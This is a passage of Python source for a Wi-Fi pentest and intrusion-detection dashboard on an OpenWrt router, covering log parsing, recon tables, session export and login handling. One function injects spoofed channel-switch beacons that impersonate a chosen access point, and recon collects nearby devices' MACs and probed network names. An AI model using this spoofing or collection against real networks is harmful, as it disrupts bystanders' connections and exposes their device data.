# WIDS (Wireless Intrusion Detection) -- server-side half
# ============================================================
# wids_monitor.py (the standalone script started as the "wids" job --
# see start_job() usage in /api/wids/start below) does all the actual
# packet sniffing and writes one JSON object per line to its log file.
# Everything here is just: maintain the known-networks baseline file
# it reads, and parse its log back out into something the dashboard's
# WIDS tab can render as a table instead of a raw JSON-lines dump.

def load_known_networks():
    """known_networks.json -> list of {"ssid", "bssid", "privacy"}.
    Missing/corrupt file just means nothing's been added yet."""
    if not os.path.exists(KNOWN_NETWORKS_FILE):
        return []
    try:
        with open(KNOWN_NETWORKS_FILE) as f:
            return json.load(f)
    except (OSError, ValueError):
        return []


def save_known_networks(networks):
    os.makedirs(os.path.dirname(KNOWN_NETWORKS_FILE), exist_ok=True)
    with open(KNOWN_NETWORKS_FILE, "w") as f:
        json.dump(networks, f)


# ------------------------------------------------------------------------
# RECON "SEEN BEFORE" HISTORY
# ------------------------------------------------------------------------
# A small in-memory cache of RECON_HISTORY_FILE, kept alongside the
# file itself so repeated calls don't have to re-read+re-parse JSON
# off disk every time. _RECON_HISTORY_LAST_WRITE tracks when we last
# actually wrote the cache back out, so see update_recon_history()'s
# docstring for why writes are throttled rather than immediate.
_RECON_HISTORY_CACHE = None
_RECON_HISTORY_LAST_WRITE = 0.0
RECON_HISTORY_WRITE_INTERVAL = 30  # seconds


def load_recon_history():
    """RECON_HISTORY_FILE -> dict keyed by BSSID. Missing/corrupt file
    just means nothing's been recorded yet (e.g. right after this
    feature was first added, or history was just cleared)."""
    global _RECON_HISTORY_CACHE
    if _RECON_HISTORY_CACHE is not None:
        return _RECON_HISTORY_CACHE
    if not os.path.exists(RECON_HISTORY_FILE):
        _RECON_HISTORY_CACHE = {}
        return _RECON_HISTORY_CACHE
    try:
        with open(RECON_HISTORY_FILE) as f:
            _RECON_HISTORY_CACHE = json.load(f)
    except (OSError, ValueError):
        _RECON_HISTORY_CACHE = {}
    return _RECON_HISTORY_CACHE


def save_recon_history(history):
    os.makedirs(os.path.dirname(RECON_HISTORY_FILE), exist_ok=True)
    with open(RECON_HISTORY_FILE, "w") as f:
        json.dump(history, f)


def update_recon_history(aps):
    """
    Call this every time a fresh batch of APs comes back from Recon
    (see /api/recon/aps). Folds each AP into the in-memory history
    cache -- a first_seen/last_seen timestamp pair and a running
    "times_seen" count per BSSID -- so something that keeps
    reappearing over the course of the day gets flagged, not just
    whatever happens to be on screen in the CURRENT scan.

    "times_seen" counts how many polling snapshots this BSSID showed
    up in, not literally how many separate times you started Recon --
    think of it as a rough "how long has this stuck around" number,
    bigger meaning more persistently visible, not a precise session
    count.

    Writing to disk is deliberately THROTTLED to once every
    RECON_HISTORY_WRITE_INTERVAL seconds, no matter how often this
    function itself gets called (the dashboard polls /api/recon/aps
    every few seconds while Recon is running). This is a router with
    flash storage, not a spinning hard drive -- flash wears out a
    little more with every write, so batching writes instead of doing
    one per poll meaningfully extends the life of the storage. The
    in-memory numbers you see in the UI are always fully up to date;
    only the on-disk copy can lag behind by up to half a minute.
    """
    global _RECON_HISTORY_LAST_WRITE
    history = load_recon_history()
    now = time.time()
    for ap in aps:
        bssid = ap["bssid"]
        entry = history.get(bssid)
        if entry is None:
            history[bssid] = {
                "essid": ap["essid"],
                "vendor": ap.get("vendor", "Unknown"),
                "first_seen": now,
                "last_seen": now,
                "times_seen": 1,
            }
        else:
            entry["last_seen"] = now
            entry["times_seen"] += 1
            # A network's ESSID/vendor can look different between
            # sightings (renamed SSID, or a vendor lookup added later)
            # -- always keep the most recently-seen values rather than
            # whatever they were the very first time.
            entry["essid"] = ap["essid"]
            entry["vendor"] = ap.get("vendor", entry.get("vendor", "Unknown"))

    if now - _RECON_HISTORY_LAST_WRITE >= RECON_HISTORY_WRITE_INTERVAL:
        save_recon_history(history)
        _RECON_HISTORY_LAST_WRITE = now


def clear_recon_history():
    """Wipes both the in-memory cache and the on-disk file -- used by
    the "Clear history" button, since this data accumulates
    automatically and some people will reasonably want to start
    fresh (new location, don't want last week's devices lingering)."""
    global _RECON_HISTORY_CACHE, _RECON_HISTORY_LAST_WRITE
    _RECON_HISTORY_CACHE = {}
    _RECON_HISTORY_LAST_WRITE = time.time()
    save_recon_history({})


def get_csa_mode():
    """Current CSA detection mode ('simple' or 'corroborated')."""
    try:
        with open(CSA_MODE_FILE) as f:
            mode = f.read().strip()
        return mode if mode in ("simple", "corroborated") else "simple"
    except OSError:
        return "simple"


def set_csa_mode(mode):
    """Write the CSA mode file; the monitor re-reads it each window."""
    if mode not in ("simple", "corroborated"):
        return False, "mode must be 'simple' or 'corroborated'"
    try:
        os.makedirs(os.path.dirname(CSA_MODE_FILE), exist_ok=True)
        with open(CSA_MODE_FILE, "w") as f:
            f.write(mode)
        return True, mode
    except OSError as e:
        return False, str(e)


def csa_send(bssid, cur_channel, new_channel, count=40, ssid="", csa_count=3):
    """
    Inject a short burst of SPOOFED CSA beacons (via flood_tool.py) so you
    can watch the CSA detector catch them live. Runs on the Alfa's mon0 --
    the SAME interface the WIDS monitor listens on, so a TX burst here and
    the monitor's RX coexist (one socket sends, one receives). Finite burst
    (not a job): it returns when done.
    """
    mon = ensure_monitor_iface()
    if not mon:
        return {"ok": False, "message": "Alfa not available (off or unplugged). "
                "Turn it on from the Uplink tab."}
    # Put mon0 on the current channel so the frames go out there (and the
    # WIDS monitor, sharing mon0, hears them). This also moves the monitor
    # to that channel -- which is what you want for the demo anyway.
    if cur_channel:
        run_quiet(["iw", "dev", mon, "set", "channel", str(cur_channel)])
    cmd = ["python3", FLOOD_TOOL_SCRIPT, "--iface", mon, "--mode", "csa",
           "--bssid", bssid, "--new-channel", str(new_channel),
           "--csa-count", str(csa_count), "--count", str(count), "--pps", "50"]
    if cur_channel:
        cmd += ["--channel", str(cur_channel)]
    if ssid:
        cmd += ["--ssid", ssid]
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=count / 50.0 + 15)
    except Exception as e:
        return {"ok": False, "message": f"CSA send failed: {e}"}
    if r.returncode != 0:
        reason = (r.stderr or "injection failed").strip().splitlines()[-1:]
        return {"ok": False, "message": reason[0] if reason else "injection failed"}
    where = f" on ch {cur_channel}" if cur_channel else ""
    return {"ok": True, "message": f"Sent {count} CSA frames spoofing {bssid} → "
            f"announce move to ch {new_channel}{where}."}


def parse_csa_log(limit=100):
    """
    Read the CSA event log (one JSON object per line, written by
    wids_monitor.py) and split it into:
      flagged  -- confirmed detections (newest first), the main table
      pending  -- BSSIDs currently being watched in corroborated mode
                  (announced a move, not yet confirmed/denied)
    'pending' is derived from each BSSID's most recent event: it's only
    pending if its latest event still says so (a later cleared/flagged/
    unverified event takes it out of the pending list).
    """
    flagged = []
    latest = {}   # bssid -> its most recent event
    if not os.path.exists(CSA_LOG):
        return {"flagged": [], "pending": []}
    try:
        with open(CSA_LOG) as f:
            for line in f:
                line = line.strip()
                if not line:
                    continue
                try:
                    obj = json.loads(line)
                except ValueError:
                    continue
                if obj.get("type") != "csa_event":
                    continue
                b = obj.get("bssid")
                if b:
                    latest[b] = obj
                if obj.get("status") == "flagged":
                    flagged.append(obj)
    except OSError:
        return {"flagged": [], "pending": []}
    flagged.reverse()   # newest first, like every other activity list
    pending = [o for o in latest.values() if o.get("status") == "pending"]
    return {"flagged": flagged[:limit], "pending": pending}


def parse_wids_log(logfile, max_alerts=200):
    """
    Reads wids_monitor.py's log (one JSON object per line) and turns
    it into what the dashboard actually wants to show:
      - "alerts": the most recent `max_alerts` alert lines, newest
        first -- this list IS the alert history (no separate
        database; the job's own log file is the record, which is
        also why it gets folded into the session-export report).
      - "pmf": the LATEST PMF status seen for each BSSID (a dict, so
        the dashboard just shows one row per AP, not one row per
        beacon it happened to catch).
      - "last_heartbeat": the most recent timestamp seen of ANY kind
        -- lets the UI show "still watching" / "no data yet" instead
        of guessing from job_status() alone.
    tail_lines() already exists for the plain-text logs (recon,
    mana, ...); wids.log is JSON-lines instead, so it gets its own
    small parser rather than reusing that one.
    """
    alerts = []
    pmf = {}
    client_pmf = {}
    last_ts = None

    if not os.path.exists(logfile):
        return {"alerts": alerts, "pmf": pmf, "client_pmf": client_pmf,
                "last_heartbeat": last_ts}

    # Read the whole file -- alerts are sparse (only written when
    # something's actually wrong, plus one heartbeat per window), so
    # even a long-running job's log stays small. Malformed lines (a
    # partial write caught mid-flush) are skipped rather than
    # crashing the whole parse.
    with open(logfile, "r", errors="replace") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            try:
                obj = json.loads(line)
            except ValueError:
                continue

            last_ts = obj.get("ts", last_ts)
            if obj.get("type") == "alert":
                alerts.append(obj)
            elif obj.get("type") == "pmf":
                pmf[obj["bssid"]] = obj  # later lines overwrite earlier -- "latest wins"
            elif obj.get("type") == "client_pmf":
                client_pmf[obj["client"]] = obj  # latest (re)assoc wins per client

    alerts.reverse()  # newest first, matching every other "recent activity" list in this app
    return {"alerts": alerts[:max_alerts], "pmf": pmf, "client_pmf": client_pmf,
            "last_heartbeat": last_ts}


def parse_locate_log(logfile):
    """
    Reads the "locate" job's log and returns just the latest "rssi"
    reading (plus how long ago it was), which is all the live meter
    on the dashboard needs -- the whole point is the CURRENT number,
    not a history of past ones. Only reads the tail of the file (same
    tail_lines() helper the plain-text job logs use) since this job
    can run for a while during an active walk-around and we don't
    want to re-read a growing file from the start every poll.
    """
    if not os.path.exists(logfile):
        return {"mac": None, "dbm": None, "avg_dbm": None, "age_sec": None}

    lines = tail_lines(logfile, 50)
    latest_rssi = None
    mac = None
    for line in reversed(lines):  # walk backwards -- we only want the newest "rssi" line
        line = line.strip()
        if not line:
            continue
        try:
            obj = json.loads(line)
        except ValueError:
            continue
        if obj.get("type") == "rssi":
            latest_rssi = obj
            break
        if mac is None and "mac" in obj:
            mac = obj["mac"]  # fall back to the startup/heartbeat line's mac if no reading yet

    if latest_rssi is None:
        return {"mac": mac, "dbm": None, "avg_dbm": None, "age_sec": None}

    return {
        "mac": latest_rssi["mac"],
        "dbm": latest_rssi["dbm"],
        "avg_dbm": latest_rssi["avg_dbm"],
        "age_sec": round(time.time() - latest_rssi["ts"], 1),
    }


def get_system_status():
    """Snapshot of radio/storage state for the dashboard's home page."""
    return {
        "time": datetime.now().isoformat(),
        "uptime": run_quiet(["uptime"]),
        "interfaces": get_cached_interfaces(),
        "overlay_space": run_quiet(["df", "-h", "/overlay"]),
        "data_space": run_quiet(["df", "-h", CONFIG["DATA_MOUNT"]]),  # mSATA
        "monitor_iface": CONFIG["MONITOR_IFACE"],
        "jobs": {name: job_status(name) for name in ("recon", "capture", "deauth", "kto", "wps", "mana", "mana_dns", "wids", "locate")},
    }


# ------------------------------------------------------------------------
# RECON RESULTS PARSING
# ------------------------------------------------------------------------
# airodump-ng's --write option produces several files per run (.cap,
# .csv, .kismet.csv, .kismet.netxml) sharing a timestamped prefix. We
# only care about the plain .csv here. That file has TWO sections — a
# list of APs, then (after a blank line) a list of client stations —
# so parsing has to stop at the blank line rather than reading the
# whole file as one table.

def find_latest_recon_csv():
    """Return the path to the most recently modified recon CSV, or None."""
    candidates = [
        f for f in os.listdir(CAPTURES_DIR)
        if f.endswith(".csv")
        and not f.endswith(".kismet.csv")  # Kismet's own CSV schema -- different columns
        and not f.endswith(".log.csv")     # aircrack-ng's "logcsv" format -- also different columns
    ]
    if not candidates:
        return None
    candidates.sort(
        key=lambda f: os.path.getmtime(os.path.join(CAPTURES_DIR, f)), reverse=True
    )
    return os.path.join(CAPTURES_DIR, candidates[0])


def parse_recon_aps(csv_path):
    """
    Parse just the AP section of an airodump-ng CSV into a list of dicts
    (bssid, channel, privacy, power, essid). Uses the csv module rather
    than a naive split(",") because ESSIDs can themselves contain commas.
    """
    with open(csv_path, "r", errors="replace", newline="") as f:
        content = f.read()

    # The AP section ends at the first blank line (before the client
    # list that airodump-ng appends after it). Split on whichever line
    # ending this file actually uses.
    for sep in ("\r\n\r\n", "\n\n"):
        if sep in content:
            ap_section = content.split(sep)[0]
            break
    else:
        ap_section = content

    rows = list(csv.reader(io.StringIO(ap_section)))
    aps = []
    for row in rows:
        # airodump-ng's CSV starts with a blank line before the real
        # header, so a fixed rows[1:] skip isn't reliable -- it skips
        # the blank line but leaves the header itself in, which then
        # shows up as a fake AP row (bssid="BSSID", essid="ESSID").
        # Skip both explicitly instead of relying on position.
        if not row or row[0].strip() == "BSSID":
            continue
        if len(row) < 14:
            continue  # a short/malformed row — skip rather than crash
        bssid = row[0].strip()
        aps.append({
            "bssid": bssid,
            "channel": row[3].strip(),
            "privacy": row[5].strip(),
            "power": row[8].strip(),
            "essid": row[13].strip(),
            "vendor": lookup_vendor(bssid),
        })
    return aps


def parse_recon_clients(csv_path):
    """
    Parse the STATION section of an airodump-ng CSV -- the part AFTER
    the blank-line separator that parse_recon_aps() stops at. Each row
    here is one client device that was seen, whether or not it was
    ever actually associated with an AP -- a device just sending probe
    requests for a remembered network shows up here too, in the
    "Probed ESSIDs" column, which is exactly the "clients probed" data
    the session export wants.
    """
    with open(csv_path, "r", errors="replace", newline="") as f:
        content = f.read()

    # Same split-on-blank-line approach as parse_recon_aps(), but we
    # want the SECOND half this time (everything after that blank
    # line), not the first.
    station_section = None
    for sep in ("\r\n\r\n", "\n\n"):
        if sep in content:
            station_section = content.split(sep, 1)[1]
            break
    if station_section is None:
        return []  # no blank-line separator yet -- recon just started

    rows = list(csv.reader(io.StringIO(station_section)))
    clients = []
    for row in rows:
        if not row or row[0].strip() == "Station MAC":
            continue  # blank row, or the station-section's own header row
        if len(row) < 6:
            continue  # short/malformed row -- skip rather than crash

        # airodump-ng's real columns here are:
        #   Station MAC, First time seen, Last time seen, Power,
        #   # packets, BSSID, Probed ESSIDs
        # "Probed ESSIDs" is itself a comma-separated list, so anything
        # from column 6 onward needs rejoining with commas rather than
        # trusting column 6 alone to hold all of it.
        mac = row[0].strip()
        clients.append({
            "mac": mac,
            "power": row[3].strip(),
            "packets": row[4].strip(),
            "bssid": row[5].strip(),  # "(not associated)" if it's only probing
            "probed_essids": ",".join(c.strip() for c in row[6:]).strip(", "),
            "vendor": lookup_vendor(mac),
        })
    return clients


# ------------------------------------------------------------------------
# ACTIVITY STATS & MOOD
# ------------------------------------------------------------------------
# Two small, read-only "how's it going" signals for the dashboard:
#   - get_daily_stats()  -> the numbers for the Status tab ("APs seen
#     today", etc.)
#   - get_mood()         -> feeds the little fox-face widget (think
#     Pwnagotchi's mood, just much simpler: no ML, just "is a job
#     running, and how recently did a file actually change").
# Neither one invents new state to track -- both just read what's
# already on disk (recon CSVs, capture files, job statuses), so they
# can't drift out of sync with reality and they survive a dashboard
# restart with nothing lost.

def get_daily_stats():
    """
    Aggregates "today" numbers across every recon CSV written today
    (today meaning the router's own clock, same clock the CSV
    filenames are timestamped from). Dedupes by BSSID/MAC/ESSID so
    running recon five times today doesn't count the same AP five
    times.

    Also throws in captures_total -- a count of EVERY capture file
    ever saved, not just today's -- since "today" resets to zero each
    morning and a running total is more satisfying to watch climb
    during a multi-day conference than a number that keeps restarting.
    """
    today = datetime.now().date()
    seen_bssids = set()
    seen_clients = set()
    seen_ssids = set()
    captures_today = 0
    captures_total = 0

    if os.path.isdir(CAPTURES_DIR):
        for fname in os.listdir(CAPTURES_DIR):
            full = os.path.join(CAPTURES_DIR, fname)
            try:
                mtime_date = datetime.fromtimestamp(os.path.getmtime(full)).date()
            except OSError:
                continue  # file vanished between listdir() and getmtime() -- skip it

            is_capture_file = fname.endswith(".pcap") or fname.endswith(".cap")
            if is_capture_file:
                captures_total += 1  # counted regardless of date

            if mtime_date != today:
                continue  # everything below this line is "today only"

            if is_capture_file:
                captures_today += 1

            if (
                fname.endswith(".csv")
                and not fname.endswith(".kismet.csv")
                and not fname.endswith(".log.csv")
            ):
                for ap in parse_recon_aps(full):
                    if ap["bssid"]:
                        seen_bssids.add(ap["bssid"])
                    if ap["essid"]:
                        seen_ssids.add(ap["essid"])
                for client in parse_recon_clients(full):
                    if client["mac"]:
                        seen_clients.add(client["mac"])

    return {
        "aps_seen_today": len(seen_bssids),
        "ssids_seen_today": len(seen_ssids),
        "clients_probed_today": len(seen_clients),
        "captures_today": captures_today,
        "captures_total": captures_total,
    }


# How many seconds since the last file changed in CAPTURES_DIR before
# the mood tips from one state to the next. Tweak these to taste --
# they're just thresholds, not anything airodump/tcpdump care about.
_MOOD_THRESHOLDS = {
    "excited_seconds": 20,   # a file changed THIS recently -> something just happened
    "curious_seconds": 120,  # changed a couple minutes ago -> still "recently active"
    "sleepy_seconds": 300,   # nothing for 5+ minutes -> bored
}


def _latest_activity_ts():
    """Newest modification time across every file in CAPTURES_DIR, or
    None if that folder is empty (nothing has run yet)."""
    latest = None
    if os.path.isdir(CAPTURES_DIR):
        for fname in os.listdir(CAPTURES_DIR):
            full = os.path.join(CAPTURES_DIR, fname)
            try:
                mtime = os.path.getmtime(full)
            except OSError:
                continue
            if latest is None or mtime > latest:
                latest = mtime
    return latest


def get_mood():
    """
    Picks one mood word based on two cheap signals: is ANY job
    currently running, and how long ago did a file in CAPTURES_DIR
    last actually change. The frontend maps each word to a little fox
    face/animation -- this function only ever returns the word, never
    anything about how to draw it, so the look can change later
    without touching this logic.
    """
    running_jobs = [
        name for name in ("recon", "capture", "deauth", "kto", "wps", "mana", "mana_dns", "wids", "locate")
        if job_status(name)["running"]
    ]
    latest = _latest_activity_ts()
    age = (time.time() - latest) if latest is not None else None

    if age is not None and age <= _MOOD_THRESHOLDS["excited_seconds"] and running_jobs:
        mood = "excited"       # a job's running AND just wrote something -- peak excitement
    elif running_jobs:
        mood = "alert"         # working, but nothing new in the last few seconds
    elif age is not None and age <= _MOOD_THRESHOLDS["curious_seconds"]:
        mood = "curious"       # nothing running, but something happened recently
    elif age is None or age > _MOOD_THRESHOLDS["sleepy_seconds"]:
        mood = "sleepy"        # quiet for a while (or forever, if age is None)
    else:
        mood = "idle"          # the in-between: not sleepy yet, not curious anymore

    return {
        "mood": mood,
        "jobs_running": running_jobs,
        "seconds_since_activity": round(age) if age is not None else None,
    }


# ------------------------------------------------------------------------
# SESSION EXPORT
# ------------------------------------------------------------------------
# Bundles one demo's worth of results -- APs seen, clients probed,
# capture files, and the tool logs -- into a single zip under
# EXPORTS_DIR, so you can hand someone ONE file after a talk instead of
# walking them through /mnt/data/kitsune-dashboard by hand.

def build_session_report():
    """
    Builds the zip and returns its path. Contents:
      - report.md     a human-readable Markdown summary (AP table,
                       client/probed-ESSID table, capture file list)
      - captures/      every capture file currently on disk
      - logs/          the recon/capture/wps/mana/mana_dns logs

    Uses the LATEST recon CSV only (not every CSV from today, unlike
    get_daily_stats() above) -- an export is "here's what THIS run
    found", not a running daily tally.
    """
    ts = datetime.now().strftime("%Y%m%d-%H%M%S")
    zip_path = os.path.join(EXPORTS_DIR, f"session-{ts}.zip")

    csv_path = find_latest_recon_csv()
    aps = parse_recon_aps(csv_path) if csv_path else []
    clients = parse_recon_clients(csv_path) if csv_path else []

    capture_files = sorted(os.listdir(CAPTURES_DIR)) if os.path.isdir(CAPTURES_DIR) else []

    # Build the human-readable report as Markdown tables -- this is
    # the part someone can actually read without re-opening every file
    # in Wireshark/aircrack-ng themselves.
    lines = [
        "# Kitsune session report",
        "",
        f"Generated: {datetime.now().isoformat()}",
        "",
        f"## Access points seen ({len(aps)})",
        "",
        "| BSSID | Channel | Privacy | Power | ESSID |",
        "|---|---|---|---|---|",
    ]
    for ap in aps:
        lines.append(f"| {ap['bssid']} | {ap['channel']} | {ap['privacy']} | {ap['power']} | {ap['essid']} |")

    lines += [
        "",
        f"## Clients probed ({len(clients)})",
        "",
        "| MAC | Associated BSSID | Power | Packets | Probed ESSIDs |",
        "|---|---|---|---|---|",
    ]
    for c in clients:
        lines.append(f"| {c['mac']} | {c['bssid']} | {c['power']} | {c['packets']} | {c['probed_essids']} |")

    lines += [
        "",
        f"## Capture files included ({len(capture_files)})",
        "",
    ]
    for fname in capture_files:
        size_kb = round(os.path.getsize(os.path.join(CAPTURES_DIR, fname)) / 1024, 1)
        lines.append(f"- {fname} ({size_kb} KB)")

    # WIDS alert history -- the raw wids.log is also included below
    # (same as every other job's log), but this table is the readable
    # version: what the passive monitor actually flagged during this
    # run, oldest first so it reads as a timeline.
    wids_data = parse_wids_log(os.path.join(LOGS_DIR, "wids.log"), max_alerts=10000)
    wids_alerts = list(reversed(wids_data["alerts"]))  # parse_wids_log returns newest-first; a report reads better oldest-first
    lines += [
        "",
        f"## WIDS alerts ({len(wids_alerts)})",
        "",
        "| Time | Kind | Details |",
        "|---|---|---|",
    ]
    for a in wids_alerts:
        when = datetime.fromtimestamp(a["ts"]).strftime("%H:%M:%S") if a.get("ts") else "?"
        kind = a.get("kind", "?")
        if kind == "rogue_ap":
            details = f"SSID '{a['ssid']}' seen from {a['bssid']} (known: {', '.join(a['known_bssids'])})"
        elif kind == "privacy_downgrade":
            details = f"'{a['ssid']}' ({a['bssid']}) now {a['seen_privacy']}, expected {a['expected_privacy']}"
        elif kind == "deauth_flood":
            details = f"{a['count']} deauth/disassoc frames in {a['window_sec']}s between {a['addr1']} and {a['addr2']}"
        else:
            details = str(a)
        lines.append(f"| {when} | {kind} | {details} |")

    report_markdown = "\n".join(lines)

    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("report.md", report_markdown)
        for fname in capture_files:
            zf.write(os.path.join(CAPTURES_DIR, fname), arcname=f"captures/{fname}")
        for job in ("recon", "capture", "deauth", "kto", "wps", "mana", "mana_dns", "wids", "locate"):
            logfile = os.path.join(LOGS_DIR, f"{job}.log")
            if os.path.exists(logfile):
                zf.write(logfile, arcname=f"logs/{job}.log")

    return zip_path


# ------------------------------------------------------------------------
# DASHBOARD LOGIN (HTTP Basic Auth)
# ------------------------------------------------------------------------
# Right now, with no login, anyone who can reach port 8080 -- anyone on
# the venue WiFi, not just someone at the podium -- can hit every
# endpoint on this dashboard: start Mana against whoever walks by, or
# reboot/shutdown the router mid-talk. A real commercial pentest AP box requires a
# login before any of that. This is the stdlib-only equivalent: plain
# HTTP Basic Auth, which every browser already knows how to prompt
# for, so there's no custom login PAGE to build -- the browser's own
# native popup handles it.
#
# Credentials live OUTSIDE this script, in AUTH_FILE on the mSATA, so
# redeploying server.py (which happens a lot) never resets the
# password. The FIRST time this runs with no AUTH_FILE present, a
# random password is generated and printed to the console ONCE --
# after that, only its salted hash is ever written to disk, never the
# password itself.

def _hash_password(password, salt):
    """
    PBKDF2-HMAC-SHA256 with 100,000 iterations -- deliberately slow,
    so that if AUTH_FILE's hash ever leaked, brute-forcing it costs far
    more than one guess per microsecond. All stdlib (hashlib) -- no
    extra packages needed.
    """
    return hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 100_000).hex()


def _load_or_create_auth():
    """
    Returns {"user": str, "salt": bytes, "hash": hex str}. Creates
    AUTH_FILE with a freshly generated random password the first time
    this ever runs -- that's the ONLY time the password is visible in
    plaintext anywhere, printed once to the console so you can write it
    down.
    """
    if os.path.exists(AUTH_FILE):
        with open(AUTH_FILE, "r") as f:
            data = json.load(f)
        data["salt"] = bytes.fromhex(data["salt"])
        return data

    user = "admin"
    password = secrets.token_urlsafe(9)  # ~12 random URL-safe characters
    salt = secrets.token_bytes(16)
    data = {"user": user, "salt": salt.hex(), "hash": _hash_password(password, salt)}

    with open(AUTH_FILE, "w") as f:
        json.dump(data, f)
    os.chmod(AUTH_FILE, 0o600)  # root-only -- this file IS credential material

    print("=" * 70)
    print(" FIRST RUN: generated a dashboard login.")
    print(f"   user:     {user}")
    print(f"   password: {password}")
    print(" This password is shown ONLY this once -- it is never saved")
    print(" anywhere itself, only its hash. Write it down now.")
    print(f" To reset it, delete {AUTH_FILE} and restart -- a new")
    print(" random password will be generated the same way.")
    print("=" * 70)

    data["salt"] = salt
    return data


# Loaded once at import time (so the random-password generation above
# only ever happens on a genuine first run, not on every request), then
# read/written through the lock below as the password is checked or
# changed.
_AUTH = _load_or_create_auth()
_auth_lock = threading.Lock()


def _check_credentials(user, password):
    """
    True only if BOTH the username and password match. Checks the
    username with the same constant-time comparison as the password
    (hmac.compare_digest) rather than a plain ==, so a wrong username
    can't return faster than a wrong password and leak, via timing,
    which of the two was wrong.
    """
    with _auth_lock:
        expected_user = _AUTH["user"]
        salt = _AUTH["salt"]
        expected_hash = _AUTH["hash"]
    user_ok = hmac.compare_digest(user.encode(), expected_user.encode())
    hash_ok = hmac.compare_digest(_hash_password(password, salt), expected_hash)
    return user_ok and hash_ok


def _set_password(new_password):
    """Rotates to a brand new random salt + hash and persists it --
    used by /api/auth/change_password."""
    with _auth_lock:
        salt = secrets.token_bytes(16)
        _AUTH["salt"] = salt
        _AUTH["hash"] = _hash_password(new_password, salt)
        with open(AUTH_FILE, "w") as f:
            json.dump({"user": _AUTH["user"], "salt": salt.hex(), "hash": _AUTH["hash"]}, f)
        os.chmod(AUTH_FILE, 0o600)


# ------------------------------------------------------------------------
# WIFI UPLINK HELPERS
# ------------------------------------------------------------------------
# "Uplink" = where this router's own internet connection comes from:
# either the Ethernet WAN port (interface "wan"), or a WiFi network it
# joins as a client (interface "wwan"/"wwan0", set up by
# uplink-setup.sh). Only one of the two is ever brought up at a time --
# switching modes means bringing one down and the other up, not running
# both together.
#
# These helpers talk to OpenWrt's own tools (ubus, uci, iwinfo, ifup/
# ifdown) rather than touching the network stack directly, same as the
# rest of this file leans on existing CLI tools instead of reinventing
# them.

def ubus_json(args):
    """
    Run `ubus call <args>` and parse the JSON it prints back.
    Returns None on any failure -- a missing section, bad JSON, ubus
    erroring out -- rather than raising. Callers treat None as "don't
    know yet", which is the normal state right after a reboot or before
    a WiFi connection has been attempted.
    """
    try:
        result = subprocess.run(
            ["ubus", "call"] + args, capture_output=True, text=True, timeout=5
        )
        if result.returncode != 0:
            return None
        return json.loads(result.stdout)
    except Exception:
        return None


def get_ifname_for_section(section):
    """
    Find the actual kernel interface name (something like phy0-sta0)
    for a given wifi-iface section name. We don't hardcode these names
    because OpenWrt assigns them at runtime and the exact pattern
    varies by driver -- asking ubus for the live wireless status is
    the correct way to find one, instead of guessing.
    """
    status = ubus_json(["network.wireless", "status"])
    if not status:
        return None
    for radio in status.values():
        for iface in radio.get("interfaces", []):
            if iface.get("section") == section:
                return iface.get("ifname")
    return None


# Cache of which radios actually have usable channels. A radio's
# hardware capability doesn't change while the router is running, so we
# probe each radio once and reuse the answer.
_radio_available_cache = {}


def is_radio_available(radio):
    """
    True if `radio`'s hardware actually has at least one usable channel.

    Why this exists: the R8000's secondary Broadcom radios come up under
    the brcmfmac driver as a phy that even ACCEPTS an AP config in
    software -- but every channel in every band is marked "(disabled)",
    because the driver can't read a valid regulatory/channel table for
    them. Such a radio can never transmit or receive, so offering role
    or SSID controls for it just wastes the user's time. This lets the
    dashboard grey it out instead of pretending it works.

    How: radioN maps to phyN (which is how `iw dev` names the interfaces
    on this box -- phy0-ap0, phy1-ap0), so we read `iw phy<N> info` and
    look at its frequency lines. If there ARE frequency lines but every
    one is "(disabled)", the radio has no usable channel -> unavailable.
    On any uncertainty (no trailing number, phy not found, iw errors) we
    default to True, so a working radio is never hidden by mistake.
    """
    if radio in _radio_available_cache:
        return _radio_available_cache[radio]

    result = True  # default: assume usable unless we clearly prove otherwise
    m = re.search(r"(\d+)$", radio)          # "radio1" -> "1"
    if m:
        phy = "phy" + m.group(1)
        info = run_quiet(["iw", phy, "info"])
        if info and not info.startswith("error:"):
            # Each "* NNNN MHz [ch] (...)" line is one channel the radio
            # knows about; "(disabled)" means it can't be used.
            freq_lines = [ln for ln in info.splitlines() if "MHz" in ln]
            if freq_lines and all("disabled" in ln for ln in freq_lines):
                result = False

    _radio_available_cache[radio] = result
    return result


def get_radio_role(radio):
    """
    Which role a radio is currently in:
      'off' -- BOTH its AP and STA wifi-iface sections are disabled
      'sta' -- its STA wifi-iface is the enabled one
      'ap'  -- otherwise (the default)
    Reads the live uci values rather than assuming, since this can be
    flipped at any time from the dashboard (or by hand over SSH).
    """
    cfg = CONFIG["RADIOS"].get(radio)
    if not cfg:
        return None
    ap_disabled = run_quiet(["uci", "get", f"wireless.{cfg['ap_section']}.disabled"]).strip()
    sta_disabled = run_quiet(["uci", "get", f"wireless.{cfg['sta_section']}.disabled"]).strip()
    if ap_disabled == "1" and sta_disabled == "1":
        return "off"
    return "sta" if sta_disabled == "0" else "ap"


def set_radio_role(radio, role):
    """
    Flip `radio` ("radio0"/"radio1") to whichever `role` ("off", "sta",
    or "ap") is asked for, by setting the "disabled" uci value on each
    of that physical radio's two wifi-iface sections and reloading so
    it takes effect. A radio is only ever in ONE of these three states
    -- off means neither section is enabled, never both at once.

    Safe to call every time, even if that role is already active -- it
    just re-sets the same uci values and reloads again, which costs a
    couple of seconds but can't leave things half-switched.

    Leaving STA role (going to "ap" or "off") also brings that radio's
    uplink network down first, so a half-connected WiFi uplink doesn't
    stick around as a dangling interface after you've flipped away
    from it.
    """
    cfg = CONFIG["RADIOS"].get(radio)
    if not cfg:
        return False, f"unknown radio '{radio}'"
    if role not in ("sta", "ap", "off"):
        return False, "role must be 'sta', 'ap', or 'off'"

    # A radio whose channels are all driver-disabled (e.g. the R8000's
    # dead Broadcom radio1) can't actually come up as AP or STA. "off"
    # is still allowed so you can always shut a flaky radio down.
    if role in ("ap", "sta") and not is_radio_available(radio):
        return False, f"{radio} has no usable channels (driver/hardware limitation) -- can't bring it up."

    if role == "sta":
        run_quiet(["uci", "set", f"wireless.{cfg['ap_section']}.disabled=1"])
        run_quiet(["uci", "set", f"wireless.{cfg['sta_section']}.disabled=0"])
    elif role == "off":
        # Neither section enabled -- the radio does nothing at all.
        run_quiet(["ifdown", cfg["network"]])
